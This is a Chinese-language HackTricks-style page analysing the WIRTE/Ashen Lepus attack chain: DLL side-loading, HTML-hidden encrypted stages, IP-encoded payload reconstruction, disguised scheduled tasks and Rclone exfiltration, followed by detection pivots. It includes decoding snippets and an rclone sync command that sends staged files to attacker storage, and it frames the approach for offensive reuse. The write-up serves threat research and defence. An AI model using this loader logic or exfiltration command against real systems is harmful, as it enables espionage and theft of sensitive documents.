# <span class="translation-source-anchor" id="advanced-dll-side-loading-with-html-embedded-payload-staging"></span>利用 HTML 嵌入式载荷暂存的高级 DLL 侧加载

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tradecraft-overview"></span>攻击手法概述

Ashen Lepus（又名 WIRTE）将一种可重复使用的攻击模式武器化，串联 DLL 侧加载、分阶段投放的 HTML 载荷和模块化 .NET 后门，在中东外交网络中建立持久化。任何攻击者都可以复用这项技术，因为它依赖于：<sup>[[1]](#references)</sup>

- **基于压缩包的社会工程**：良性的 PDF 文件会指示目标从文件共享网站下载 RAR 压缩包。压缩包内包含一个看似真实的文档查看器 EXE、一个以可信库命名的恶意 DLL（例如 `netutils.dll`、`srvcli.dll`、`dwampi.dll`、`wtsapi32.dll`），以及一个诱饵文件 `Document.pdf`。
- **滥用 DLL 搜索顺序**：受害者双击 EXE 后，Windows 会从当前目录解析 DLL 导入项，恶意加载器（AshenLoader）便在受信任的进程中执行，同时打开诱饵 PDF 以避免引起怀疑。
- **利用系统自带工具进行暂存**：后续每个阶段（AshenStager → AshenOrchestrator → 各模块）都会在需要前保持不落盘，并以加密数据块的形式隐藏在看似无害的 HTML 响应中传送。

## <span class="translation-source-anchor" id="multi-stage-side-loading-chain"></span>多阶段侧加载链

1. **诱饵 EXE → AshenLoader**：EXE 通过侧加载方式加载 AshenLoader；后者执行主机侦察，以 AES-CTR 加密侦察数据，并将其放入不断轮换的参数（例如 `token=`、`id=`、`q=` 或 `auth=`）中，通过看似 API 的路径（例如 `/api/v2/account`）发送 POST 请求。<sup>[[1]](#references)</sup>
2. **提取 HTML 内容**：只有当客户端 IP 的地理位置指向目标区域，且 `User-Agent` 与植入程序匹配时，C2 才会泄露下一阶段，从而挫败沙箱分析。检查通过后，HTTP 正文会包含一个 `<headerp>...</headerp>` 数据块，其中是经过 Base64/AES-CTR 加密的 AshenStager 载荷。
3. **第二次侧加载**：AshenStager 与另一个会导入 `wtsapi32.dll` 的合法二进制文件一同部署。注入该二进制文件的恶意副本会获取更多 HTML，这次从中提取 `<article>...</article>`，以还原 AshenOrchestrator。
4. **AshenOrchestrator**：一个模块化的 .NET 控制器，用于解码 Base64 编码的 JSON 配置。配置中的 `tg` 和 `au` 字段会拼接并哈希，生成 AES 密钥，用来解密 `xrk`。由此得到的字节会作为 XOR 密钥，供之后获取的每个模块数据块使用。
5. **模块投递**：每个模块的信息都通过 HTML 注释描述，注释会将解析器重定向到任意标签，从而绕过只查找 `<headerp>` 或 `<article>` 的静态规则。模块包括持久化（`PR*`）、卸载程序（`UN*`）、侦察（`SN`）、屏幕捕获（`SCT`）和文件浏览（`FE`）。

### <span class="translation-source-anchor" id="html-container-parsing-pattern"></span>HTML 容器解析模式

```csharp
var tag = Regex.Match(html, "<!--\s*TAG:\s*<(.*?)>\s*-->").Groups[1].Value;
var base64 = Regex.Match(html, $"<{tag}>(.*?)</{tag}>", RegexOptions.Singleline).Groups[1].Value;
var aesBytes = AesCtrDecrypt(Convert.FromBase64String(base64), key, nonce);
var module = XorBytes(aesBytes, xorKey);
LoadModule(JsonDocument.Parse(Encoding.UTF8.GetString(module)));
```

即使防御者封锁或剥除特定元素，攻击者也只需更改 HTML 注释中提示的标签，即可恢复投递。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-extraction-helper-python"></span>快速提取辅助脚本（Python）

```python
import base64, re, requests

html = requests.get(url, headers={"User-Agent": ua}).text
tag = re.search(r"<!--\s*TAG:\s*<(.*?)>\s*-->", html, re.I).group(1)
b64 = re.search(fr"<{tag}>(.*?)</{tag}>", html, re.S | re.I).group(1)
blob = base64.b64decode(b64)
# decrypt blob with AES-CTR, then XOR if required
```

## <span class="translation-source-anchor" id="html-staging-evasion-parallels"></span>HTML 暂存规避手法的相似之处

Talos 最近关于 HTML 走私的研究指出，载荷会以 Base64 字符串的形式隐藏在 HTML 附件的 `<script>` 块中，并在运行时通过 JavaScript 解码。<sup>[[2]](#references)</sup> 同样的技巧也可用于 C2 响应：将加密数据块暂存在 script 标签（或其他 DOM 元素）中，并在 AES/XOR 处理前于内存中解码，使页面看起来像普通 HTML。Talos 还展示了在 script 标签中采用分层混淆（重命名标识符，并结合 Base64/Caesar/AES）的做法，这与暂存在 HTML 中的 C2 数据块非常契合。<sup>[[2]](#references)</sup> Talos 后续关于**隐藏文本加盐**的文章也与此相关：只要在 Base64 内容中插入无关的 HTML 注释或空白，就足以绕过简单的正则表达式提取器，同时仍可轻松地在浏览器端重建内容。<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="recent-variant-notes-2024-2025"></span>近期变种说明（2024—2025）

- Check Point 观察到，WIRTE 在 2024 年的行动仍依赖基于压缩包的侧加载，但将 `propsys.dll`（stagerx64）用作第一阶段。该暂存器使用 Base64 + XOR（密钥 `53`）解码下一载荷，使用硬编码的 `User-Agent` 发送 HTTP 请求，并提取嵌入在 HTML 标签之间的加密数据块。在一个分支中，攻击者通过 `RtlIpv4StringToAddressA` 解码一长串嵌入式 IP 字符串来重建阶段载荷，然后将其拼接成载荷字节。<sup>[[3]](#references)</sup>
- OWN-CERT 曾记录过早期 WIRTE 工具：其侧载的 `wtsapi32.dll` 投放器使用 Base64 + TEA 保护字符串，并将 DLL 名称本身用作解密密钥；随后，它对主机识别数据进行 XOR/Base64 混淆，再将数据发送至 C2。<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="reconstructing-ip-encoded-stages"></span>重建 IP 编码的阶段载荷

WIRTE 在 2024 年的 `propsys.dll` 分支表明，下一个 PE 不必以一个连续的 HTML 数据块形式存放。加载器可以将阶段载荷字节存储为点分四段字符串，再使用 `RtlIpv4StringToAddressA` 将其重建， 这种模式与 Hive 的 **IPfuscation** 技术手法密切相关。<sup>[[3]](#references)[[5]](#references)</sup>在实际操作中，如果攻击者希望 HTML 页面包含看似无害的 IOC 或配置数据，而非明显的 Base64 载荷，这种做法就很实用。

```python
import pathlib, re, socket

text = pathlib.Path("stage.txt").read_text(encoding="utf-8")
ips = re.findall(r'((?:\d{1,3}\.){3}\d{1,3})', text)
blob = b"".join(socket.inet_aton(ip) for ip in ips)
pathlib.Path("stage.bin").write_bytes(blob)
```

如果还原出的字节以 `MZ` 开头，那么你很可能已经直接重建了下一个 PE。如果不是，请检查是否存在前置的 XOR/Base64 层，或地址之间的小段分隔符。

## <span class="translation-source-anchor" id="swappable-dll-names--host-rotation"></span>可替换的 DLL 名称与主机轮换

这种模式的一大优势是，**HTML/AES/XOR 分阶段载入后端可以保持不变，只需更换侧载组合**。WIRTE 在不同活动中轮换使用 `netutils.dll`、`srvcli.dll`、`dwampi.dll`、`wtsapi32.dll` 和 `propsys.dll`，这很有用，因为：<sup>[[1]](#references)[[3]](#references)</sup>

- `propsys.dll` 和 `wtsapi32.dll` 都是常见的 Windows DLL 名称，防御人员会预期它们存在于 `%System32%` / `%SysWOW64%` 中。
- 诸如 **HijackLibs** 这样的公开目录已经映射了许多会从复制的应用程序目录加载这些 DLL 名称的二进制文件，因此操作人员无需重新设计分阶段载入器，就能换用其他宿主程序。
- 只需针对每个宿主程序调整导出接口即可。HTML 解析器、AES/XOR 例程和模块加载器通常都能原样移植到转发代理 DLL 中。

对于进攻性实验室工作而言，这意味着你可以把问题拆分为 **（1）找到一个稳定的、已签名的宿主程序，确保它能在本地解析你选定的 DLL 名称**，以及 **（2）在该 DLL 后复用相同的分阶段 HTML 加载器逻辑**。

## <span class="translation-source-anchor" id="crypto--c2-hardening"></span>加密与 C2 加固

- **全程使用 AES-CTR**：当前的加载器会嵌入 256 位密钥和随机数（例如 `{9a 20 51 98 ...}`），并可选择在解密前后使用诸如 `msasn1.dll` 这样的字符串增加一层 XOR 处理。<sup>[[1]](#references)</sup>
- **密钥材料的变化**：早期加载器使用 Base64 + TEA 保护嵌入的字符串，解密密钥则由恶意 DLL 的名称派生（例如 `wtsapi32.dll`）。<sup>[[4]](#references)</sup>
- **基础设施拆分与子域名伪装**：分阶段载入服务器按工具分别部署，托管于不同的 ASN 之下，有时还会使用看似合法的子域名作为前端，因此暴露一个阶段不会牵连其余部分。
- **侦察数据隐匿传输**：枚举数据如今也包括 Program Files 目录清单，用于发现高价值应用程序；这些数据在离开主机前始终会经过加密。
- **URI 频繁变换**：查询参数和 REST 路径会在不同活动间轮换（`/api/v1/account?token=` → `/api/v2/account?auth=`），使脆弱的检测规则失效。
- **固定 User-Agent 与安全重定向**：C2 基础设施只会响应完全匹配的 UA 字符串，否则就会重定向到无害的新闻/健康网站，以融入正常流量。
- **门控式投递**：服务器会按地理位置限制访问，且只响应真实植入程序。未经批准的客户端会收到看起来无可疑之处的 HTML。

## <span class="translation-source-anchor" id="persistence--execution-loop"></span>持久化与执行循环

AshenStager 会创建伪装成 Windows 维护任务的计划任务，并通过 `svchost.exe` 执行，例如：<sup>[[1]](#references)</sup>

- `C:\Windows\System32\Tasks\Windows\WindowsDefenderUpdate\Windows Defender Updater`
- `C:\Windows\System32\Tasks\Windows\WindowsServicesUpdate\Windows Services Updater`
- `C:\Windows\System32\Tasks\Automatic Windows Update`

这些任务会在启动时或定期重新启动侧载链，确保 AshenOrchestrator 无需再次写入磁盘即可请求新模块。

## <span class="translation-source-anchor" id="using-benign-sync-clients-for-exfiltration"></span>利用良性同步客户端进行数据窃取

攻击者通过专用模块，将外交文件暂存于 `C:\Users\Public`（所有用户均可读取且不显可疑），随后下载合法的 [Rclone](https://rclone.org/) 二进制文件，将该目录同步到攻击者的存储空间。Unit42 指出，这是首次观察到该攻击者使用 Rclone 窃取数据，这也符合滥用合法同步工具以混入正常流量的更广泛趋势：<sup>[[1]](#references)</sup>

1. **暂存**：将目标文件复制/收集到 `C:\Users\Public\{campaign}\`。
2. **配置**：提供一份 Rclone 配置文件，指向攻击者控制的 HTTPS 端点（例如 `api.technology-system[.]com`）。
3. **同步**：运行 `rclone sync "C:\Users\Public\campaign" remote:ingest --transfers 4 --bwlimit 4M --quiet`，使流量看起来像正常的云备份。

由于 Rclone 被广泛用于合法备份工作流，防御人员应重点关注异常执行情况（新出现的二进制文件、可疑远程端点，或突然同步 `C:\Users\Public` 中的内容）。

## <span class="translation-source-anchor" id="detection-pivots"></span>检测切入点

- 对意外从用户可写路径加载 DLL 的**已签名进程**发出警报（使用 Procmon 筛选器和 `Get-ProcessMitigation -Module`），尤其是在 DLL 名称与 `netutils`、`srvcli`、`dwampi`、`wtsapi32` 或 `propsys` 重合时。<sup>[[6]](#references)</sup>
- 检查可疑 HTTPS 响应中是否存在**嵌入在异常标签中的大型 Base64 数据块**，或由 `<!-- TAG: <xyz> -->` 注释保护的内容。
- 先规范化 HTML：**提取 Base64 前先移除注释并合并空白字符**，因为类似隐藏文本加盐的规避手法会将载荷拆分到注释边界之间。
- 将 HTML 搜寻范围扩展至 `<script>` 块内的 **Base64 字符串**（类似 HTML 走私的暂存方式），这些内容会在 AES/XOR 处理前通过 JavaScript 解码。
- 搜寻反复调用 **`RtlIpv4StringToAddressA` 后接缓冲区组装**的情况，尤其是在周围字符串是冗长的 IPv4 地址列表，而非真实网络目标时。
- 搜寻运行 `svchost.exe` 时带有非服务参数，或指向投放器目录的**计划任务**。
- 跟踪**C2 重定向**：这类重定向仅在收到完全匹配的 `User-Agent` 字符串时返回载荷，否则会跳转到合法的新闻/健康网站。
- 监控出现在 IT 管理位置之外的 **Rclone** 二进制文件、新建的 `rclone.conf` 文件，以及从 `C:\Users\Public` 等暂存目录拉取数据的同步任务。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [与哈马斯有关联的 Ashen Lepus 组织以新型 AshTag 恶意软件套件为目标攻击中东外交机构](https://unit42.paloaltonetworks.com/hamas-affiliate-ashen-lepus-uses-new-malware-suite-ashtag/)
- [2] [隐藏在标签之间：深入了解 HTML 走私中的规避技术](https://blog.talosintelligence.com/hidden-between-the-tags-insights-into-evasion-techniques-in-html-smuggling/)
- [3] [与哈马斯有关联的威胁行为者 WIRTE 继续在中东开展行动，并转向破坏性活动](https://research.checkpoint.com/2024/hamas-affiliated-threat-actor-expands-to-disruptive-activity/)
- [4] [WIRTE：寻找逝去的时光](https://www.own.security/en/ressources/blog/wirte-analyse-campagne-cyber-own-cert)
- [5] [Hive 勒索软件采用新型 IP 混淆技术以规避检测](https://www.sentinelone.com/blog/hive-ransomware-deploys-novel-ipfuscation-technique/)
- [6] [可能从非系统位置侧载系统 DLL](https://detection.fyi/sigmahq/sigma/windows/image_load/image_load_side_load_from_non_system_location/)
- [7] [利用隐藏文本加盐为电子邮件威胁增添伪装](https://blog.talosintelligence.com/seasoning-email-threats-with-hidden-text-salting/)

{{#include ../../../banners/hacktricks-training.md}}
